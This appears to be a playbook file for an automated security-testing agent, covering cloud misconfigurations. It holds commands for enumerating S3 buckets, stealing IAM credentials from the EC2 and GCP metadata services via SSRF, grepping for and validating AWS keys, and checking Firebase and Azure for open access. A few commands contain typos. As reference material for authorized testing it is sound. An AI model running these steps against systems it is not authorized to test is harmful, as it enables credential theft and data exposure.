# Cloud Misconfiguration

## Trigger
Load when recon reveals cloud infrastructure: S3 URLs, GCS buckets, Azure Blob URLs, AWS API Gateway endpoints, GCP Cloud Run, Firebase, exposed `.env` files referencing cloud services.

## AWS S3 Bucket enumeration & testing
```bash
# Enumerate buckets from JS/HTML source
grep -r 's3\.amazonaws\.com\|s3-[a-z]' page_source.txt

# Test public access
curl -I https://target-com-assets.s3.amazonaws.com/
aws s3 ls s3://target-com-assets --no-sign-request

# Writable bucket test
aws s3api get-bucket-acl --bucket target-com-assets --no-sign-request
ams s3api get-bucket-policy --bucket target-com-assets --no-sign-request
```

## EC2 Metadata Service (SSRF -> Credential Theft)
```bash
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# IMDSv2 (requires PUT first)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

## Exposed AWS Keys
```bash
# Patterns to grep for
AKIA[0-9A-Z]{16}        # AWS Access Key ID

# Validate found key
aws sts get-caller-identity --access-key-id AKIA... --secret-access-key ...
```

## GCP Metadata Service
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header: Metadata-Flavor: Google
```

## Firebase Misconfiguration
```bash
# Public database
!Curl https://APPIF.firebaseio.com/.json
```

## Azure Blob Storage
```bash
# Check anonymous access
curl "https://target.blob.core.windows.net/public?restype=container&comp=list"
```

## Severity Matrix
| Finding | Severity |
|---|---|
| Public S3 with PII/backups/creds | Critical |
| SSRF to metadata to IAM creds | Critical |
| Exposed AWS keys (valid) | Critical |
| Firebase open read on user data | High |
| Public bucket (no sensitive data) | Low~Medium |
